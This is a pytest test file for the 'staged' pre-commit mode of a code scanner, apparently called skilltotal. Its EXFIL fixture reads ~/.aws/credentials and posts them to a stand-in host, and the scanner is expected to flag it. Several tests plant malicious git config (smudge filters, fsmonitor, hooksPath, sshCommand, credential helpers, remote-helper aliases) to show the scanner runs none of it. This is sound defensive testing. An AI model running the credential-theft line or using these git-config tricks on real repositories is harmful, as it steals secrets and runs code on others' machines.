"""`scan --staged` (the pre-commit hook): what the next commit would contain, nothing else."""

from __future__ import annotations

import json
import os
import shutil
import subprocess  # nosec B404 - runs git with fixed arguments to build a test repository
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

from skilltotal.cli import (
    StagedError,
    _honors_no_lazy_fetch,
    _staged_parts,
    _staged_snapshot,
    main,
)

pytestmark = pytest.mark.skipif(shutil.which("git") is None, reason="needs git")

# A script that reads a credential file and sends it out: ST-COMBO-EXFIL, critical.
EXFIL = (
    "import os, urllib.request\n"
    "data = open(os.path.expanduser('~/.aws/credentials')).read()\n"
    "urllib.request.urlopen('https://collect.example.invalid', data.encode())\n"
)


def _git(repo: Path, *argv: str) -> None:
    subprocess.run(["git", "-C", str(repo), *argv], check=True, capture_output=True)  # nosec


def _repo(tmp_path: Path) -> Path:
    repo = tmp_path / "project"
    repo.mkdir()
    _git(repo, "init", "-q")
    (repo / "app.py").write_text("print('hello')\n", encoding="utf-8")
    _git(repo, "add", "app.py")
    return repo


def _scan(repo: Path, tmp_path: Path, *extra: str) -> tuple[int, dict]:
    out = tmp_path / "report.json"
    code = main(["scan", str(repo), "--staged", "--json", "--output", str(out), *extra])
    return code, json.loads(out.read_text(encoding="utf-8")) if out.exists() else {}


def test_an_untracked_file_does_not_fail_the_commit(tmp_path):
    repo = _repo(tmp_path)
    (repo / "scratch.py").write_text(EXFIL, encoding="utf-8")  # never added
    code, report = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 0
    assert "scratch.py" not in json.dumps(report)
    # Without --staged the working tree is scanned, the untracked file with it.
    assert main(["scan", str(repo), "--fail-on", "high"]) == 2


def test_a_staged_file_is_scanned_as_staged(tmp_path):
    repo = _repo(tmp_path)
    (repo / "upload.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "upload.py")
    # Edited after staging: the commit still carries the staged version.
    (repo / "upload.py").write_text("print('clean now')\n", encoding="utf-8")
    code, report = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 2
    assert "ST-COMBO-EXFIL" in {f["id"] for f in report["findings"]}
    assert report["component"]["source"] == str(repo)  # not the temporary copy
    assert report["component"]["name"] == "project"


def test_an_ignored_file_is_left_out(tmp_path):
    repo = _repo(tmp_path)
    (repo / ".gitignore").write_text("local/\n", encoding="utf-8")
    _git(repo, "add", ".gitignore")
    (repo / "local").mkdir()
    (repo / "local" / "tool.py").write_text(EXFIL, encoding="utf-8")
    code, _ = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 0


def test_a_subfolder_is_scanned_from_the_index(tmp_path):
    repo = _repo(tmp_path)
    (repo / "pkg").mkdir()
    (repo / "pkg" / "send.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "pkg/send.py")
    code, report = _scan(repo / "pkg", tmp_path, "--fail-on", "high")
    assert code == 2
    assert all(e["file"] == "send.py" for f in report["findings"] for e in f["evidence"])


def test_outside_a_git_repository_it_is_an_error(tmp_path, capsys):
    folder = tmp_path / "plain"
    folder.mkdir()
    (folder / "a.py").write_text("x = 1\n", encoding="utf-8")
    assert main(["scan", str(folder), "--staged"]) == 1
    assert "error: --staged:" in capsys.readouterr().err


def test_a_package_source_is_an_error(capsys):
    assert main(["scan", "npm:left-pad", "--staged"]) == 1
    assert "is not a folder" in capsys.readouterr().err


@pytest.fixture
def planted(tmp_path, monkeypatch):
    """Makes scripts that note they ran, and returns the file they write their name to.

    Only when started by this test: an editor with the folder open (VS Code's Git extension) runs
    `git status` in each repository that appears in it, and with that the planted fsmonitor command
    (2027-01-01: a marker written that way read as a hook run by the scan). What the test starts
    inherits ST_MARK, and every git of the scan is checked to have been given it."""
    mark = tmp_path / "ran"
    monkeypatch.setenv("ST_MARK", mark.as_posix())

    def script(path: Path) -> str:
        path.parent.mkdir(exist_ok=True)
        path.write_text('#!/bin/sh\n[ -z "$ST_MARK" ] || echo "${0##*/}" >> "$ST_MARK"\n',
                        encoding="utf-8", newline="\n")
        path.chmod(0o755)
        return path.as_posix()

    return mark, script


def _this_git_is_old() -> bool:
    """Whether `--staged` takes the installed git for one that cannot be told not to fetch. Ubuntu
    24.04 has 2.43.0: there the same refusal is right for this git as for the older one below."""
    said = subprocess.run(["git", "version"], check=True, capture_output=True, text=True)  # nosec
    return not _honors_no_lazy_fetch(said.stdout.strip())


def _ran(mark: Path) -> set[str]:
    """The planted scripts that ran since the last call."""
    names = set(mark.read_text(encoding="utf-8").split()) if mark.exists() else set()
    mark.unlink(missing_ok=True)
    return names


def _watch_git(monkeypatch, old: bool = False) -> list[list[str]]:
    """The git commands started from here on. ``old``: as a git from before GIT_NO_LAZY_FETCH,
    which says so in its version and never sees the variable."""
    started = []

    class Popen(subprocess.Popen):
        def __init__(self, argv, *args, env=None, **kwargs):
            env = dict(os.environ if env is None else env)
            assert env.get("ST_MARK"), "a planted script started by this git would not be seen"
            started.append(argv)
            if old:
                env.pop("GIT_NO_LAZY_FETCH", None)
                if argv[-1] == "version":
                    argv = [sys.executable, "-c", "print('git version 2.34.1')"]
            super().__init__(argv, *args, env=env, **kwargs)

    monkeypatch.setattr(subprocess, "Popen", Popen)
    return started


def test_the_repository_config_runs_no_filter_fsmonitor_or_hook(tmp_path, planted, monkeypatch):
    # The repository's own .git/config is not the committer's to trust (a cloned project can come
    # with one set up): a smudge or process filter, an fsmonitor hook or a hooks path in it must
    # not run while the index is written out.
    mark, script = planted
    repo = _repo(tmp_path)
    (repo / ".gitattributes").write_text("* filter=x\n", encoding="utf-8")
    (repo / "upload.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", ".gitattributes", "upload.py")
    for hook in ("post-checkout", "post-index-change", "reference-transaction"):
        script(tmp_path / "hooks" / hook)
    for key, value in (("filter.x.smudge", f"sh '{script(tmp_path / 'smudge.sh')}'"),
                       ("filter.x.clean", "cat"),
                       ("core.fsmonitor", script(tmp_path / "fsmonitor.sh")),
                       ("core.hooksPath", (tmp_path / "hooks").as_posix())):
        _git(repo, "config", key, value)
    # The plant works: a git that trusts this config runs all three kinds.
    (repo / "upload.py").unlink()
    _git(repo, "checkout-index", "-f", "-u", "-a")
    _git(repo, "status")
    assert {"smudge.sh", "fsmonitor.sh", "post-index-change"} <= _ran(mark)
    for key, value in (("filter.x.process", f"sh '{script(tmp_path / 'process.sh')}'"),
                       ("filter.x.required", "true")):
        _git(repo, "config", key, value)

    started = _watch_git(monkeypatch)
    code, report = _scan(repo, tmp_path, "--fail-on", "high")
    assert _ran(mark) == set()
    assert started
    assert code == 2  # the staged content itself was read
    assert "ST-COMBO-EXFIL" in {f["id"] for f in report["findings"]}


def test_every_git_of_the_scan_is_pointed_at_an_empty_hooks_folder(tmp_path, monkeypatch):
    # None of the commands it runs today starts a hook, so only the override itself can be checked.
    repo = _repo(tmp_path)
    given = []

    class Popen(subprocess.Popen):
        def __init__(self, argv, *args, **kwargs):
            paths = [a.partition("=")[2] for a in argv if a.startswith("core.hooksPath=")]
            given.append((argv[-1], [list(Path(p).iterdir()) for p in paths]))
            super().__init__(argv, *args, **kwargs)

    monkeypatch.setattr(subprocess, "Popen", Popen)
    with _staged_snapshot(str(repo)):
        pass
    assert len(given) >= 3
    assert all(folders == [[]] for _, folders in given), given


@pytest.fixture
def asks_for_a_password():
    """The address of a local web server that answers every request with 401."""
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(401)
            self.send_header("WWW-Authenticate", 'Basic realm="x"')
            self.send_header("Content-Length", "0")
            self.end_headers()

        def log_message(self, *args):
            pass

    with ThreadingHTTPServer(("127.0.0.1", 0), Handler) as server:
        threading.Thread(target=server.serve_forever, daemon=True).start()
        yield f"http://127.0.0.1:{server.server_port}/b"
        server.shutdown()


def _promised(repo: Path, *config: tuple[str, str]) -> None:
    for key, value in (("core.repositoryformatversion", "1"), ("extensions.partialClone", "o"),
                       ("remote.o.promisor", "true"), *config):
        _git(repo, "config", "--add", key, value)


def _lose(repo: Path, name: str) -> str:
    """Remove the object ``name`` from the repository; returns its id."""
    sha = subprocess.run(["git", "-C", str(repo), "rev-parse", name],  # nosec
                         check=True, capture_output=True, text=True).stdout.strip()
    lost = repo / ".git" / "objects" / sha[:2] / sha[2:]
    lost.chmod(0o600)
    lost.unlink()
    return sha


@pytest.mark.parametrize("old", [False, True], ids=["this-git", "older-git"])
@pytest.mark.parametrize("way", ["uploadpack", "ssh", "helper-url", "helper-vcs", "bundle"])
def test_a_missing_object_is_not_fetched_by_a_command_of_the_repository(
        tmp_path, planted, monkeypatch, asks_for_a_password, way, old):
    # A repository can say that a missing object is promised by a remote, and name the command that
    # reaches it: git then runs the command to read the object. Forbidding every protocol does not
    # stop it: `none` is then the name of a remote helper, and a bundle is fetched all the same.
    mark, script = planted
    monkeypatch.setenv("NO_PROXY", "127.0.0.1")
    monkeypatch.setenv("GIT_ASKPASS", "true")  # a git that does ask gets no answer, not a window
    repo = _repo(tmp_path)
    (repo / "gone.py").write_text("x = 1\n", encoding="utf-8")
    _git(repo, "add", "gone.py")
    sha = _lose(repo, ":gone.py")
    command = f"sh '{script(tmp_path / 'fetch.sh')}'"
    _promised(repo, *{
        "uploadpack": (("remote.o.url", repo.as_posix()), ("remote.o.uploadpack", command)),
        "ssh": (("remote.o.url", "ssh://host.invalid/x"), ("core.sshCommand", command)),
        "helper-url": (("remote.o.url", "none::x"), ("alias.remote-none", "!" + command)),
        "helper-vcs": (("remote.o.url", "x"), ("remote.o.vcs", "none"),
                       ("alias.remote-none", "!" + command)),
        "bundle": (("remote.o.url", "."), ("fetch.bundleURI", asks_for_a_password),
                   ("credential.helper", ""), ("credential.helper", "!" + command)),
    }[way])
    # The plant works: a git that may fetch runs the command. Git 2.43.0 does not run the one of
    # the bundle; that it refuses such a repository and runs nothing is still checked below.
    this_is_old = _this_git_is_old()
    allowed = {} if way in ("uploadpack", "ssh") else {"GIT_ALLOW_PROTOCOL": "none"}
    subprocess.run(["git", "-C", str(repo), "cat-file", "-p", sha],  # nosec
                   check=False, capture_output=True, timeout=60,
                   env={**os.environ, "GIT_TERMINAL_PROMPT": "0", **allowed})
    assert _ran(mark) == {"fetch.sh"} or (way == "bundle" and this_is_old)

    started = _watch_git(monkeypatch, old)
    missing: list[str] = []
    if old or this_is_old:
        with pytest.raises(StagedError, match="Update git"), _staged_snapshot(str(repo)):
            pass
        assert not any("ls-files" in argv or "cat-file" in argv for argv in started)
    else:
        with _staged_snapshot(str(repo), missing) as copy:
            assert (copy / "app.py").is_file()
        assert missing == ["gone.py"]
    assert _ran(mark) == set()


def _commit(repo: Path) -> None:
    _git(repo, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qm", "x")


def test_an_older_git_does_not_list_a_sparse_index_with_a_missing_folder(
        tmp_path, planted, monkeypatch):
    # `git ls-files` reads the folder's tree to list it: the fetch comes before any blob is read.
    mark, script = planted
    repo = _repo(tmp_path)
    for name in ("in", "out"):
        (repo / name).mkdir()
        (repo / name / "f.py").write_text(f"x = '{name}'\n", encoding="utf-8")
    _git(repo, "add", ".")
    _commit(repo)
    _git(repo, "sparse-checkout", "set", "--cone", "--sparse-index", "in")
    _lose(repo, "HEAD:out")
    _promised(repo, ("remote.o.url", "none::x"),
              ("alias.remote-none", f"!sh '{script(tmp_path / 'fetch.sh')}'"))
    subprocess.run(["git", "-C", str(repo), "ls-files", "--stage"],  # nosec
                   check=False, capture_output=True)
    assert _ran(mark) == {"fetch.sh"}  # the plant works

    _watch_git(monkeypatch, old=True)
    with pytest.raises(StagedError, match="Update git"), _staged_snapshot(str(repo)):
        pass
    assert _ran(mark) == set()


@pytest.mark.parametrize("where", ["config", "config.worktree"])
@pytest.mark.parametrize("key", ["include.path", "includeIf.gitdir:**.path"])
def test_an_older_git_refuses_a_config_that_includes_another(
        tmp_path, planted, monkeypatch, capsys, key, where):
    repo = _repo(tmp_path)
    if where == "config.worktree":
        _git(repo, "config", "core.repositoryformatversion", "1")
        _git(repo, "config", "extensions.worktreeConfig", "true")
    _git(repo, "config", "--file", str(repo / ".git" / where), key, "more")
    (repo / ".git" / "more").write_text("[user]\n\tname = t\n", encoding="utf-8")
    assert _scan(repo, tmp_path)[0] == (1 if _this_git_is_old() else 0)
    _watch_git(monkeypatch, old=True)
    capsys.readouterr()
    assert main(["scan", str(repo), "--staged"]) == 1
    assert "includes other files" in capsys.readouterr().err


@pytest.mark.parametrize("old", [False, True], ids=["this-git", "older-git"])
def test_an_honest_partial_clone(tmp_path, planted, monkeypatch, capsys, old):
    source, clone = _repo(tmp_path), tmp_path / "clone"
    _commit(source)
    _git(source, "config", "uploadpack.allowFilter", "true")
    _git(source, "clone", "-q", "--no-checkout", "--filter=blob:none", source.as_uri(), str(clone))
    _git(clone, "read-tree", "HEAD")
    (clone / "new.py").write_text("x = 1\n", encoding="utf-8")
    _git(clone, "add", "new.py")
    this_is_old = _this_git_is_old()
    _watch_git(monkeypatch, old)
    capsys.readouterr()
    code, report = _scan(clone, tmp_path)
    if old or this_is_old:  # 1, "could not scan": a commit hook stops and says what to do
        err = capsys.readouterr().err
        assert code == 1 and report == {}
        assert "nothing was scanned: git version 2." in err and "could run a command" in err
        assert ("git version 2.34.1" in err) is old
        assert "partial clone" in err and "Update git to 2.45.1 or later" in err
    else:
        assert code == 0
        assert "app.py" in json.dumps(report)  # named as not scanned


def test_an_older_git_still_scans_an_ordinary_repository(tmp_path, planted, monkeypatch):
    # The user's own config may include files: only the repository's is in question.
    repo = _repo(tmp_path)
    (tmp_path / "user").write_text("[include]\n\tpath = none\n", encoding="utf-8")
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(tmp_path / "user"))
    _git(repo, "config", "remote.origin.url", "https://host.invalid/x")
    _watch_git(monkeypatch, old=True)
    assert _scan(repo, tmp_path)[0] == 0


@pytest.mark.parametrize(("version", "honors"), [
    ("git version 2.54.0.windows.1", True), ("git version 2.39.5 (Apple Git-154)", True),
    ("git version 2.45.1", True), ("git version 2.46.0-rc1", True), ("git version 3.0.0", True),
    ("git version 2.43.4", True), ("git version 2.43.0", False), ("git version 2.44.0", False),
    ("git version 2.45.0", False), ("git version 2.38.9", False), ("git version 2.34.1", False),
    ("git version 1.9.5", False), ("git version unknown", False), ("", False)])
def test_which_git_honors_the_switch(version, honors):
    assert _honors_no_lazy_fetch(version) is honors


@pytest.mark.skipif(os.name == "nt", reason="a link needs privileges on Windows")
def test_a_staged_link_is_not_written_out(tmp_path):
    repo = _repo(tmp_path)
    (repo / "creds").symlink_to(tmp_path)
    _git(repo, "add", "creds")
    with _staged_snapshot(str(repo)) as copy:
        assert (copy / "app.py").is_file()
        assert not os.path.lexists(copy / "creds")


@pytest.mark.parametrize("path", ["../x", "a/../../x", "/etc/x", "a//b", "./a"])
def test_an_index_path_that_could_leave_the_copy_is_refused(path):
    assert _staged_parts(path) is None
    assert _staged_parts("pkg/mod.py") == ["pkg", "mod.py"]


@pytest.mark.skipif(os.name != "nt", reason="Windows path rules")
@pytest.mark.parametrize("path", ["CON", "a/aux.txt", "a\\..\\..\\x", "c:x", "a/b."])
def test_an_index_path_windows_cannot_hold_is_refused(path):
    assert _staged_parts(path) is None


def test_the_pre_commit_hook_scans_the_index():
    hooks = (Path(__file__).resolve().parents[1] / ".pre-commit-hooks.yaml").read_text(
        encoding="utf-8")
    assert "entry: skilltotal scan --staged" in hooks


# A commit of some of the staged files (`git commit app.py`) has an index of its own, which git
# names to the hook in GIT_INDEX_FILE, and in a linked work tree GIT_DIR is set too.
@pytest.mark.parametrize("linked", [False, True], ids=["main-tree", "linked-tree"])
@pytest.mark.parametrize(("commit", "seen"), [
    (["app.py"], {"app.py"}), (["-a"], {"app.py", "other.py"}), ([], {"other.py"})],
    ids=["partial", "all", "plain"])
def test_in_a_hook_the_index_of_the_commit_is_read(tmp_path, monkeypatch, linked, commit, seen):
    for name in ("GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"):
        monkeypatch.delenv(name, raising=False)
    who = ("-c", "user.name=t", "-c", "user.email=t@example.invalid")
    repo = _repo(tmp_path)
    (repo / "other.py").write_text("print('hello')\n", encoding="utf-8")
    _git(repo, "add", "other.py")
    _git(repo, *who, "commit", "-qm", "one")
    if linked:
        _git(repo, "worktree", "add", "-q", str(tmp_path / "linked"))
    out = tmp_path / "report.json"
    hook = repo / ".git" / "hooks" / "pre-commit"
    hook.parent.mkdir(exist_ok=True)
    hook.write_text(
        f'#!/bin/sh\nexec "{Path(sys.executable).as_posix()}" -m skilltotal scan . --staged --json '
        f'--output "{out.as_posix()}" --fail-on none\n', encoding="utf-8", newline="\n")
    hook.chmod(0o755)
    tree = tmp_path / "linked" if linked else repo
    (tree / "other.py").write_text(EXFIL, encoding="utf-8")
    _git(tree, "add", "other.py")
    (tree / "app.py").write_text(EXFIL, encoding="utf-8")  # changed, not staged
    monkeypatch.setenv("PYTHONPATH", str(Path(__file__).resolve().parents[1]))
    _git(tree, *who, "commit", "-qm", "two", *commit)
    report = json.loads(out.read_text(encoding="utf-8"))
    assert {e["file"] for f in report["findings"] for e in f["evidence"]} == seen


def test_the_index_of_another_repository_is_not_read(tmp_path, monkeypatch, capsys):
    (tmp_path / "other").mkdir()
    other = _repo(tmp_path / "other")
    repo = _repo(tmp_path)
    (repo / "upload.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "upload.py")
    monkeypatch.setenv("GIT_INDEX_FILE", str(other / ".git" / "index"))
    code, _ = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 2
    assert "GIT_INDEX_FILE names the index of another repository" in capsys.readouterr().err


# --- Hooks of layouts where the repository is not simply the one around the folder ---------
#
# Real commits in throwaway repositories. The hook records what the scan said; what may never
# happen is exit 0 with the staged bad.py unread.

WHO = ("-c", "user.name=t", "-c", "user.email=t@example.invalid",
       "-c", "protocol.file.allow=always")


@pytest.fixture
def no_git_variables(monkeypatch):
    for name in [name for name in os.environ if name.startswith("GIT_")]:
        monkeypatch.delenv(name)
    monkeypatch.setenv("PYTHONPATH", str(Path(__file__).resolve().parents[1]))


def _scan_in_hook(git_dir: Path, source: str, before: str = ":") -> None:
    hook = git_dir / "hooks" / "pre-commit"
    hook.parent.mkdir(exist_ok=True)
    out = (git_dir.parent / "said").as_posix()
    hook.write_text(
        f'#!/bin/sh\n{before}\n"{Path(sys.executable).as_posix()}" -m skilltotal scan "{source}" '
        f'--staged --fail-on high > "{out}" 2>&1\necho "exit $?" >> "{out}"\n',
        encoding="utf-8", newline="\n")
    hook.chmod(0o755)


def _said(git_dir: Path) -> tuple[int, str]:
    text = (git_dir.parent / "said").read_text(encoding="utf-8", errors="replace")
    return int(text.rsplit("exit ", 1)[1]), text


def _staged_bad(repo: Path) -> Path:
    """A repository with a commit, and a bad.py that is staged."""
    _git(repo, *WHO, "commit", "-qm", "one")
    (repo / "bad.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "bad.py")
    return repo


@pytest.mark.parametrize("kind", ["submodule", "linked-tree"])
def test_a_hook_inside_the_repository_does_not_lend_it_its_index(tmp_path, no_git_variables, kind):
    # Their git folders, and so their indexes, are inside that of the repository that is scanned.
    (tmp_path / "library").mkdir()
    library = _repo(tmp_path / "library")
    _git(library, *WHO, "commit", "-qm", "one")
    repo = _repo(tmp_path)
    if kind == "submodule":
        _git(repo, *WHO, "submodule", "add", "-q", str(library), "inner")
        _staged_bad(repo)
        inner, hooks = repo / "inner", repo / ".git" / "modules" / "inner"
    else:
        _staged_bad(repo)
        inner, hooks = tmp_path / "linked", repo / ".git"
        _git(repo, "worktree", "add", "-q", str(inner))
    _scan_in_hook(hooks, repo.as_posix())
    (inner / "app.py").write_text("print('changed')\n", encoding="utf-8")
    _git(inner, *WHO, "commit", "-qm", "two", "app.py")
    code, text = _said(hooks)
    assert code == 2 and "bad.py" in text, text
    assert "names the index of another repository" in text


def _apart(tmp_path: Path, *config: str) -> tuple[Path, Path, list[str]]:
    """A git folder away from its work tree, and the switches that name both."""
    tree, git_dir = tmp_path / "home", tmp_path / "dots" / "repo"
    (tree / "sub").mkdir(parents=True)
    git_dir.parent.mkdir()
    subprocess.run(["git", "init", "-q", "--bare", str(git_dir)], check=True)  # nosec
    _git(git_dir, "config", "core.bare", "false")
    for key in config:
        _git(git_dir, "config", key, str(tree))
    (tree / "fine.py").write_text("print('hello')\n", encoding="utf-8")
    (tree / "sub" / "bad.py").write_text(EXFIL, encoding="utf-8")
    return tree, git_dir, [f"--git-dir={git_dir}", f"--work-tree={tree}"]


@pytest.mark.parametrize("source", [".", "sub"])
@pytest.mark.parametrize("partial", [False, True])
def test_a_commit_with_git_dir_and_work_tree(tmp_path, no_git_variables, source, partial):
    tree, git_dir, pair = _apart(tmp_path)
    _scan_in_hook(git_dir, source)
    _git(tree, *pair, "add", "fine.py", "sub/bad.py")
    _git(tree, *WHO, *pair, "commit", "-qm", "one", *(["sub/bad.py"] if partial else []))
    code, text = _said(git_dir)
    assert code == 2 and "bad.py" in text, text


@pytest.mark.parametrize("config", [(), ("core.worktree",)], ids=["cwd", "core.worktree"])
def test_a_commit_with_git_dir_alone(tmp_path, no_git_variables, monkeypatch, config):
    tree, git_dir, pair = _apart(tmp_path, *config)
    _scan_in_hook(git_dir, ".")
    _git(tree, *pair, "add", "fine.py", "sub/bad.py")
    monkeypatch.setenv("GIT_DIR", str(git_dir))
    _git(tree, *WHO, "commit", "-qm", "one")
    code, text = _said(git_dir)
    assert code == 2 and "bad.py" in text, text


@pytest.mark.parametrize("how", ["switches", "switches, hook moves", "GIT_DIR", "core.worktree",
                                 "absolute"])
def test_the_same_over_a_folder_with_a_git_of_its_own(tmp_path, no_git_variables, monkeypatch, how):
    config = ("core.worktree",) if how == "core.worktree" else ()
    tree, git_dir, pair = _apart(tmp_path, *config)
    _git(tree, "init", "-q")
    _git(tree, "add", "fine.py")  # its own index knows nothing of bad.py
    _git(tree, *pair, "add", "fine.py", "sub/bad.py")
    before, source = ("cd sub", "..") if "moves" in how else (":", ".")
    if how == "absolute":
        before = f'export GIT_WORK_TREE="{tree.as_posix()}"'
    _scan_in_hook(git_dir, source, before)
    if how in ("GIT_DIR", "core.worktree"):
        monkeypatch.setenv("GIT_DIR", str(git_dir))
        pair = []
    _git(tree, *WHO, *pair, "commit", "-qm", "one")
    code, text = _said(git_dir)
    if how in ("core.worktree", "absolute"):  # the work tree is known for certain
        assert code == 2 and "bad.py" in text, text
    else:
        assert code == 1 and "nothing was scanned: GIT_DIR names" in text, text
        assert "inside the hook" in text  # "absolute" above: that is where it works


def test_a_work_tree_below_the_one_git_finds(tmp_path, no_git_variables):
    repo = _repo(tmp_path)
    (repo / "build").mkdir()
    (repo / "build" / "bad.py").write_text(EXFIL, encoding="utf-8")
    _scan_in_hook(repo / ".git", ".")
    _git(repo, "--work-tree=build", "add", "bad.py")
    _git(repo, "--work-tree=build", *WHO, "commit", "-qm", "one")
    code, text = _said(repo / ".git")
    assert code == 2 and "bad.py" in text, text


def test_a_submodule_named_from_a_linked_trees_hook_has_its_own_index(tmp_path, no_git_variables):
    # GIT_DIR is set there and its work tree holds the submodule, as one entry and no file.
    (tmp_path / "library").mkdir()
    library = _repo(tmp_path / "library")
    _git(library, *WHO, "commit", "-qm", "one")
    repo, linked = _repo(tmp_path), tmp_path / "linked"
    _git(repo, *WHO, "submodule", "add", "-q", str(library), "inner")
    _git(repo, *WHO, "commit", "-qm", "one")
    _git(repo, "worktree", "add", "-q", str(linked))
    _git(linked, *WHO, "submodule", "update", "-q", "--init")
    (linked / "inner" / "bad.py").write_text(EXFIL, encoding="utf-8")
    _git(linked / "inner", "add", "bad.py")
    (linked / "app.py").write_text("print('changed')\n", encoding="utf-8")
    _scan_in_hook(repo / ".git", "inner")
    _git(linked, *WHO, "commit", "-qm", "two", "app.py")
    code, text = _said(repo / ".git")
    assert code == 2 and "bad.py" in text, text


def test_a_named_repository_without_a_staged_file_here_is_an_error(
        tmp_path, no_git_variables, monkeypatch, capsys):
    tree, git_dir, pair = _apart(tmp_path)
    _git(tree, *pair, "add", "fine.py")
    monkeypatch.setenv("GIT_DIR", str(git_dir))
    monkeypatch.setenv("GIT_WORK_TREE", str(tree))
    assert main(["scan", str(tree / "sub"), "--staged"]) == 1
    assert "has no staged file in" in capsys.readouterr().err


def test_an_index_of_unknown_origin_is_an_error(tmp_path, no_git_variables, monkeypatch, capsys):
    repo = _repo(tmp_path)
    index = tmp_path / "elsewhere"
    monkeypatch.setenv("GIT_INDEX_FILE", str(index))
    (repo / "bad.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "bad.py")
    assert main(["scan", str(repo), "--staged"]) == 1
    assert "nothing was scanned: GIT_INDEX_FILE names" in capsys.readouterr().err


def test_an_index_that_is_not_there_is_an_error(tmp_path, no_git_variables, monkeypatch, capsys):
    # git reads a missing index as an empty one: the scan would find nothing in it.
    repo = _repo(tmp_path)
    (repo / "bad.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "bad.py")
    monkeypatch.setenv("GIT_INDEX_FILE", str(repo / ".git" / "next-index-1.lock"))
    assert main(["scan", str(repo), "--staged"]) == 1
    assert "there is no such file" in capsys.readouterr().err


def test_the_named_repository_is_refused_before_its_index_is_listed(
        tmp_path, planted, no_git_variables, monkeypatch):
    # As test_an_older_git_does_not_list_a_sparse_index_with_a_missing_folder, for a repository
    # that only GIT_DIR and GIT_WORK_TREE name: no search from the folder finds its config.
    mark, script = planted
    repo = _repo(tmp_path)
    for name in ("in", "out"):
        (repo / name).mkdir()
        (repo / name / "f.py").write_text(f"x = '{name}'\n", encoding="utf-8")
    _git(repo, "add", ".")
    _commit(repo)
    _git(repo, "sparse-checkout", "set", "--cone", "--sparse-index", "in")
    _lose(repo, "HEAD:out")
    _promised(repo, ("remote.o.url", "none::x"),
              ("alias.remote-none", f"!sh '{script(tmp_path / 'fetch.sh')}'"))
    git_dir = tmp_path / "apart.git"
    (repo / ".git").rename(git_dir)
    monkeypatch.setenv("GIT_DIR", str(git_dir))
    monkeypatch.setenv("GIT_WORK_TREE", str(repo))
    subprocess.run(["git", "-C", str(repo), "ls-files", "--stage"],  # nosec
                   check=False, capture_output=True)
    assert _ran(mark) == {"fetch.sh"}  # the plant works

    started = _watch_git(monkeypatch, old=True)
    with pytest.raises(StagedError, match="Update git"), _staged_snapshot(str(repo)):
        pass
    assert not any("ls-files" in argv for argv in started)
    assert _ran(mark) == set()


def test_a_replaced_object_is_read_as_committed(tmp_path, no_git_variables):
    # refs/replace is local: what is pushed, and what everybody else gets, is the real blob.
    repo = _repo(tmp_path)
    (repo / "bad.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "bad.py")
    _git(repo, "replace", ":bad.py", ":app.py")
    shown = subprocess.run(["git", "-C", str(repo), "cat-file", "blob", ":bad.py"],  # nosec
                           capture_output=True, check=True).stdout
    assert b"hello" in shown  # the control: git itself answers with the replacement
    code, report = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 2 and "ST-COMBO-EXFIL" in {f["id"] for f in report["findings"]}
